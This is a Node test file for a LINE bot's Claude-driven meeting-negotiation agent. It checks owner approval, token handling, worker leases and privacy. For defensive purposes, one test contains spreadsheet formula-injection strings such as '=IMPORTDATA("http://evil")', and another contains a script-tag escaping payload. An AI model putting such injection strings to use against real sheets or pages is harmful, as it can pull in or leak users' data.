'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const { load, makeResponse } = require('./harness');

const OWNER = 'Uowner000000000000000000000000000';
const OTHER = 'Uother000000000000000000000000000';
const KEY = 'k'.repeat(43);
const TOKEN = 'sk-ant-oat01-' + 'a'.repeat(60);
const ROUTINE = 'trig_TESTAGENT';

function env(opts) {
  opts = opts || {};
  let fireCode = 200;
  const props = { LINE_CHANNEL_ACCESS_TOKEN: 'test-channel-token-abcdefghijklmnop', AGENT_URL: 'https://x.test/exec' };
  if (!opts.off) Object.assign(props, { AGENT_FIRE_TOKEN: TOKEN, AGENT_ROUTINE_ID: ROUTINE });
  const e = load('line-receiver/Code.gs', {
    props,
    extraSource: `var AGENT_LOCAL = { key: '${KEY}' }; var SETUP_LOCAL = { code: 'c0de', execUrl: 'https://x.test/exec', agentRoutineId: '${ROUTINE}' };`,
    router: (c) => (c.url.includes('api.anthropic.com') ? makeResponse(fireCode, {}) : makeResponse(200, '{}'))
  });
  e.ctx.setup();
  e.mocks.ss.sheets.config.data.find((r) => r[0] === 'owner_user_id')[1] = OWNER;
  e.ctx.setConfig_('agent_owner_name', 'วา');
  let seq = 0;
  const post = (ev, user) => {
    seq++;
    Object.assign(ev, { webhookEventId: 'AG' + seq, timestamp: Date.now(), replyToken: 'RT' + seq, source: { type: 'user', userId: user || OWNER } });
    const before = e.replies().length;
    e.ctx.doPost({ parameter: { key: e.mocks.props.store.WEBHOOK_KEY }, postData: { contents: JSON.stringify({ events: [ev] }) } });
    const r = e.replies();
    return r.length > before ? r[r.length - 1].payload.messages : null;
  };
  e.replies = () => e.mocks.fetch.calls.filter((c) => c.url.endsWith('/message/reply'));
  e.fires = () => e.mocks.fetch.calls.filter((c) => c.url.includes('api.anthropic.com'));
  e.pushes = () => e.mocks.fetch.calls.filter((c) => c.url.endsWith('/message/push')).map((c) => c.payload.messages[0]);
  e.setFire = (c) => { fireCode = c; };
  e.say = (text, user) => { const m = post({ type: 'message', message: { type: 'text', id: 'm', text } }, user); return m && m[0].text; };
  e.sayAll = (text) => post({ type: 'message', message: { type: 'text', id: 'm', text } });
  e.press = (data, user) => { const m = post({ type: 'postback', postback: { data } }, user); return m && m[0].text; };
  e.open = (text) => e.say(text || 'agent ต้น: นัดคุยงานกลุ่ม').match(/room=([0-9a-f]{64})/)[1];
  e.peer = (t, op, arg) => e.ctx.agentRoom(t, op, arg || {});
  e.worker = (op, arg) => JSON.parse(e.ctx.doPost({ parameter: { agent: '1' }, postData: { contents: JSON.stringify(Object.assign({ key: KEY, worker: 'w1', op }, arg)) } }).content);
  e.act = (arg) => { e.worker('claim'); const j = e.worker('next'); return e.worker('commit', Object.assign({ room: j.room, rev: j.rev, reply: 'ครับ', action: 'continue' }, arg)); };
  e.rows = (n) => e.mocks.ss.rows(n);
  e.card = () => { e.ctx.sendOutbox(); const p = e.pushes(); return p[p.length - 1]; };
  return e;
}
const buttons = (card) => card.contents.footer.contents.map((b) => b.action);
const DRAFT = { action: 'propose', title: 'ประชุมกลุ่ม', terms: ['พฤหัส 7 ม.ค. 14:00–15:00', 'ออนไลน์'] };

/** Runs a room up to the owner's approval card. */
function toCard(e) {
  const t = e.open();
  e.act(Object.assign({ suggest: 'มีเรียนพุธบ่าย' }, DRAFT));
  const d = e.peer(t, 'get').draft;
  e.peer(t, 'decide', { id: d.id, hash: d.hash, decision: 'approved' });
  return { t, d, card: e.card() };
}

test('command opens a room, answers with its link, fires the worker, and is hidden from the Q&A run', () => {
  const e = env();
  const msgs = e.sayAll('agent ต้น: นัดคุยงานกลุ่ม\nก่อนวันศุกร์');
  assert.match(msgs[0].text, /เปิดห้อง 1 ให้ ต้น/);
  assert.match(buttons(msgs[1])[0].uri, /^https:\/\/line\.me\/R\/share\?text=/);
  assert.ok(buttons(msgs[1])[0].uri.length <= 1000);
  assert.equal(e.fires().length, 1);
  assert.ok(e.fires()[0].url.includes(ROUTINE));
  assert.deepEqual(e.fires()[0].payload, { text: 'agent_work' }, 'nothing about the mission leaves with the fire');
  const ev = e.rows('events')[0];
  assert.equal(ev[11], 'done');
  assert.equal(ev[13], 'agent');
});

test('command grammar', () => {
  const p = env().ctx.agentParse_;
  const eq = (s, o) => assert.deepEqual(JSON.parse(JSON.stringify(p(s))), o, s);
  eq('agent', { cmd: 'list' });
  eq('/Agent', { cmd: 'list' });
  eq('เอเจนต์ ตอบ ๓: ว่างพุธ', { cmd: 'answer', no: '3', text: 'ว่างพุธ' });
  eq('agent บอก 2 ขอเป็นเช้า', { cmd: 'tell', no: '2', text: 'ขอเป็นเช้า' });
  eq('agent แชร์ 3, 5', { cmd: 'share', ids: ['3', '5'] });
  eq('agent จำ: ชอบประชุมออนไลน์', { cmd: 'remember', text: 'ชอบประชุมออนไลน์' });
  eq('agent จำเนียร: นัดกินข้าว', { cmd: 'open', name: 'จำเนียร', text: 'นัดกินข้าว' });
  eq('agent ตอบ 3:', { cmd: 'help' });
  assert.equal(p('agentic AI คืออะไร'), null);
  assert.equal(p('งานส่งวันไหน'), null);
});

test('nobody but the owner can command or approve', () => {
  const e = env();
  e.say('agent ต้น: นัด', OTHER);
  assert.equal(e.rows('agent_rooms').length, 0);
  const { card } = toCard(e);
  assert.equal(e.press(buttons(card)[0].data, OTHER), null);
  assert.equal(e.rows('agent_items')[0][4], 'owner_pending');
});

test('full round: draft, other side accepts, owner approves the same text, page shows it', () => {
  const e = env();
  const { t, d, card } = toCard(e);
  assert.equal(d.status, 'peer_pending');
  assert.match(JSON.stringify(card), /เช็กก่อน \(คุณเห็นคนเดียว\): มีเรียนพุธบ่าย/);
  assert.ok(!JSON.stringify(e.peer(t, 'get')).includes('มีเรียนพุธบ่าย'), 'the warning stays with the owner');
  assert.match(JSON.stringify(card), /พฤหัส 7 ม\.ค\. 14:00–15:00/);
  assert.match(e.press(buttons(card)[0].data), /อนุมัติแล้ว: ประชุมกลุ่ม/);
  const v = e.peer(t, 'get');
  assert.equal(v.draft.status, 'approved');
  assert.equal(v.status, 'done');
  assert.match(e.press(buttons(card)[1].data), /อนุมัติไปแล้ว/, 'the first decision stands');
  assert.ok(e.peer(t, 'send', { text: 'ขอเปลี่ยน' }).error);
});

test('the owner is never asked before the other side accepts, and the worker cannot approve', () => {
  const e = env();
  const t = e.open();
  e.act(DRAFT);
  e.ctx.sendOutbox();
  assert.equal(e.pushes().length, 0);
  const d = e.peer(t, 'get').draft;
  assert.match(e.press(`agx=approve&id=${d.id}&h=${d.hash.slice(0, 16)}`), /ยังตัดสินไม่ได้/);
  for (const op of ['approve', 'decide', 'owner_pending']) assert.ok(e.worker(op, { id: d.id }).error);
});

test('approval is bound to the text that was shown', () => {
  const e = env();
  const { card } = toCard(e);
  const item = e.rows('agent_items')[0];
  item[5] = item[5].replace('14:00', '08:00'); // changed after the card was sent
  assert.match(e.press(buttons(card)[0].data), /เนื้อหาไม่ตรง/);
  assert.match(e.press(buttons(card)[0].data.replace(/h=.*/, 'h=')), /เนื้อหาไม่ตรง/);
  assert.equal(e.rows('agent_items')[0][4], 'owner_pending');
});

test('an expired draft cannot be accepted or approved; a new draft replaces the old one', () => {
  const e = env();
  const a = toCard(e);
  const item = e.rows('agent_items')[0];
  const data = JSON.parse(item[5]);
  data.expires = '2020-01-01T00:00:00+07:00';
  item[5] = JSON.stringify(data);
  const h = e.ctx.agentHash_({ id: item[0], title: data.title, terms: data.terms, expires: data.expires });
  assert.match(e.press(`agx=approve&id=${item[0]}&h=${h.slice(0, 16)}`), /หมดอายุ/);
  e.peer(a.t, 'send', { text: 'ขอเปลี่ยนเวลา' });
  e.act(Object.assign({}, DRAFT, { title: 'ใหม่' }));
  assert.equal(e.peer(a.t, 'get').draft.title, 'ใหม่');
  assert.equal(e.rows('agent_items')[0][4], 'superseded');
});

test('hash equals the one my-agent computes', () => {
  const e = env();
  const a = { id: '1a2b3c4d', title: 'นัด "กลุ่ม"', terms: ['เสาร์ 14:00\nออนไลน์', 'a/b <x>'], expires: '2027-01-05T10:00:00+07:00' };
  const raw = JSON.stringify({ expires: a.expires, id: a.id, terms: a.terms, title: a.title });
  assert.equal(e.ctx.agentHash_(a), crypto.createHash('sha256').update(raw).digest('hex'));
  assert.equal(e.ctx.agentHash_(a), 'a82eb892fefb030c79cbf6a487204bb7dc29d90bf131e003c09e35ebc5ab43b3'); // from store.agreement_hash, also checked in my-agent/tests/test_hub.py
});

test('question card: suggested answer, typed answer, and both go only into the private brief', () => {
  const e = env();
  const t = e.open();
  e.act({ action: 'ask_owner', question: 'วันพุธว่างไหม', suggest: 'ว่างหลังบ่ายสาม', reply: 'ขอเช็กก่อนครับ' });
  const b = buttons(e.card());
  assert.equal(b[0].label, 'ใช้คำตอบนี้');
  assert.equal(b[1].inputOption, 'openKeyboard');
  assert.equal(b[1].fillInText, 'agent ตอบ 1: ');
  assert.equal(e.press(b[1].data), null, 'opening the keyboard says nothing');
  assert.match(e.press(b[0].data), /รับทราบ/);
  assert.match(e.press(b[0].data), /ตอบไปแล้ว/);
  e.worker('claim');
  const job = e.worker('next');
  assert.match(job.brief, /ถามว่า "วันพุธว่างไหม" ตอบว่า: ว่างหลังบ่ายสาม/);
  const seen = JSON.stringify(e.peer(t, 'get'));
  for (const s of ['วันพุธว่างไหม', 'บ่ายสาม', 'นัดคุยงานกลุ่ม']) assert.ok(!seen.includes(s), 'leaked: ' + s);
});

test('link: wrong, short or dead tokens get nothing; a token opens only its own room', () => {
  const e = env();
  const t1 = e.open();
  const t2 = e.open('agent ฝน: เรื่องอื่น');
  for (const bad of ['', 'x', 'a'.repeat(64), t1.slice(1), undefined, { length: 64 }]) assert.ok(e.peer(bad, 'get').error);
  e.act(DRAFT); // room 1
  const d = e.peer(t1, 'get').draft;
  assert.match(e.peer(t2, 'decide', { id: d.id, hash: d.hash, decision: 'approved' }).error, /ไม่พบ/);
  e.rows('agent_rooms')[0][3] = '2020-01-01T00:00:00+07:00';
  assert.match(e.peer(t1, 'get').error, /หมดอายุ/);
  e.say('agent หยุด 2');
  assert.ok(e.peer(t2, 'send', { text: 'ยังอยู่ไหม' }).error);
});

test('outside text never becomes a formula, is cleaned, and is limited', () => {
  const e = env();
  const t = e.open('agent =IMPORTXML("x"): =1+1');
  e.peer(t, 'send', { text: '=IMPORTDATA("http://evil")\u202E\u200B' });
  for (const tab of ['agent_rooms', 'agent_msgs', 'outbox']) {
    for (const row of e.rows(tab)) for (const c of row) assert.ok(!/^[=+@]/.test(String(c)), tab + ': ' + c);
  }
  assert.equal(e.peer(t, 'get').messages[0].text, '=IMPORTDATA("http://evil")');
  assert.ok(e.peer(t, 'send', { text: ' \u200B ' }).error);
  for (let i = 0; i < 60; i++) e.peer(t, 'send', { text: 'x' });
  assert.equal(e.rows('agent_msgs').length, 40);
});

test('worker door: wrong key is "Not found"; one worker at a time; stale answers are dropped', () => {
  const e = env();
  const t = e.open();
  for (const key of [undefined, '', 'k', KEY + 'x', { length: 43 }]) {
    const r = e.ctx.doPost({ parameter: { agent: '1' }, postData: { contents: JSON.stringify({ key, op: 'next', worker: 'w' }) } });
    assert.equal(r.content, 'Not found');
  }
  assert.ok(e.worker('next').error, 'no lease yet');
  e.worker('claim');
  assert.deepEqual(e.worker('claim', { worker: 'w2' }), { busy: true });
  const job = e.worker('next');
  e.peer(t, 'send', { text: 'ขอเพิ่มอีกเรื่อง' });
  assert.deepEqual(e.worker('commit', { room: job.room, rev: job.rev, reply: 'เก่า', action: 'continue' }), { stale: true });
  assert.ok(!JSON.stringify(e.peer(t, 'get')).includes('เก่า'));
  assert.deepEqual(e.worker('release'), { more: true });
  e.act({});
  assert.deepEqual(e.worker('release'), { ok: true });
  assert.equal(e.mocks.props.store.AGENT_PENDING, undefined);
});

test('firing: once while starting, none while running, at once after a clean end, again if a worker dies', () => {
  const e = env();
  const t = e.open();
  e.peer(t, 'send', { text: 'a' });
  assert.equal(e.fires().length, 1);
  e.worker('claim');
  e.peer(t, 'send', { text: 'b' });
  assert.equal(e.fires().length, 1);
  e.act({});
  e.worker('release');
  e.ctx.sendOutbox();
  assert.equal(e.fires().length, 1, 'nothing waiting');
  e.peer(t, 'send', { text: 'c' });
  assert.equal(e.fires().length, 2);
  e.worker('claim');
  e.ctx.sendOutbox();
  assert.equal(e.fires().length, 2);
  e.mocks.props.store.AGENT_LEASE = JSON.stringify({ id: 'w1', until: Date.now() - 1 });
  e.ctx.sendOutbox();
  assert.equal(e.fires().length, 3);
  e.mocks.props.store.AGENT_FIRES = JSON.stringify({ day: e.ctx.nowIso_().slice(0, 10), n: 30, at: 0 });
  e.ctx.sendOutbox();
  e.ctx.sendOutbox();
  assert.equal(e.fires().length, 3, 'daily limit');
  assert.equal(e.rows('log').filter((r) => /daily limit/.test(r[3])).length, 1);
});

test('three failures tell the owner and stop; the owner can restart it', () => {
  const e = env();
  e.open();
  e.worker('claim');
  for (let i = 0; i < 3; i++) { const j = e.worker('next'); e.worker('fail', { room: j.room, rev: j.rev, reason: 'limit' }); }
  assert.deepEqual(e.worker('next'), { idle: true });
  assert.match(e.card().text, /เรียก Claude ไม่สำเร็จ/);
  e.say('agent บอก 1: คุยต่อ');
  assert.equal(e.worker('next').room, '1');
});

test('end, turn limit and daily push cap', () => {
  const e = env();
  const t = e.open();
  e.act({ action: 'end', reply: 'ไม่เป็นไรครับ' });
  assert.equal(e.peer(t, 'get').status, 'ended');
  assert.match(e.card().text, /จบแล้วโดยไม่มีข้อตกลง/);
  const t2 = e.open();
  for (let i = 0; i < 30; i++) { e.act({}); e.peer(t2, 'send', { text: 'x' + i }); }
  assert.deepEqual(e.worker('next'), { idle: true });
  assert.equal(e.peer(t2, 'get').status, 'ended');
  for (let i = 0; i < 20; i++) e.ctx.agentNotify_('text', 'n' + i);
  assert.equal(e.rows('outbox').length, 15);
});

test('facts: pushed profile stays private until shared in LINE; guard-only entries are never shown', () => {
  const e = env();
  const facts = [{ text: 'วาเรียนการเงิน', share: 'private' }, { text: 'owner@example.com', share: 'never' }];
  assert.equal(e.worker('profile', { name: 'วา', agent_name: 'ผู้ช่วยวา', facts }).added, 2);
  assert.equal(e.worker('profile', { facts }).added, 0);
  assert.match(e.say('agent ข้อมูล'), /1 \[ลับ\] วาเรียนการเงิน/);
  assert.ok(!e.say('agent ข้อมูล').includes('owner@example.com'));
  e.say('agent แชร์ 1 2');
  assert.deepEqual(e.rows('agent_facts').map((r) => r[1]), ['shared', 'never']);
  assert.match(e.say('agent จำ: ชอบประชุมออนไลน์'), /ข้อ 3 \[ลับ\]/);
  e.say('agent ลืม 1 2');
  assert.deepEqual(e.rows('agent_facts').map((r) => r[0]), ['2', '3']);
});

test('page: needs a live token, escapes what it embeds, and the setup box stores the token', () => {
  const e = env({ off: true });
  assert.match(e.say('agent ต้น: นัด'), /ยังไม่ได้เชื่อม Claude/);
  const t = e.rows('agent_rooms')[0][1];
  e.ctx.setConfig_('agent_owner_name', '</script><b>x');
  const html = e.ctx.doGet({ parameter: { room: t } }).getContent();
  assert.ok(html.includes(t) && !html.includes('</script><b>x'));
  assert.match(e.ctx.doGet({ parameter: { room: 'a'.repeat(64) } }).getContent(), /ใช้ไม่ได้/);
  assert.equal(e.ctx.setupSaveAgentToken('c0de', 'nope').ok, false);
  assert.throws(() => e.ctx.setupSaveAgentToken('wrong', TOKEN));
  assert.equal(e.ctx.setupSaveAgentToken('c0de', TOKEN).status.agentSet, true);
  assert.equal(e.ctx.setupTestAgent('c0de').ok, true);
  e.ctx.sendOutbox();
  assert.equal(e.fires().length, 2, 'the waiting room is picked up once Claude is connected');
  assert.ok(!JSON.stringify(e.mocks.ss.sheets.log.data).includes(TOKEN));
});

test('other agents use the same calls as JSON', () => {
  const e = env();
  const t = e.open();
  const r = JSON.parse(e.ctx.doPost({ parameter: { room: t }, postData: { contents: '{"op":"send","text":"สวัสดี"}' } }).content);
  assert.equal(r.messages[0].text, 'สวัสดี');
  assert.ok(JSON.parse(e.ctx.doPost({ parameter: { room: t }, postData: { contents: 'not json' } }).content).error);
});

test('the public room page can reach only the functions meant to be public', () => {
  const fs = require('node:fs');
  const path = require('node:path');
  const dir = path.join(__dirname, '..', 'line-receiver');
  const names = [];
  for (const f of fs.readdirSync(dir).filter((n) => n.endsWith('.gs') && !n.startsWith('Local'))) {
    for (const m of fs.readFileSync(path.join(dir, f), 'utf8').matchAll(/^function (\w+)\(/gm)) if (!m[1].endsWith('_')) names.push(m[1]);
  }
  assert.deepEqual(names.sort(), ['agentRoom', 'cleanup', 'doGet', 'doPost', 'sendOutbox', 'setup', 'setupSaveAgentToken', 'setupSaveDocToken',
    'setupSaveQaToken', 'setupSaveToken', 'setupStatus', 'setupSwitchWebhook', 'setupTestAgent', 'setupTestDoc', 'setupTestQa', 'showSetupInfo']);
  const e = env();
  for (const n of ['setup', 'showSetupInfo', 'cleanup', 'sendOutbox']) assert.equal(e.ctx[n](), undefined, n + ' returns nothing to a caller');
});
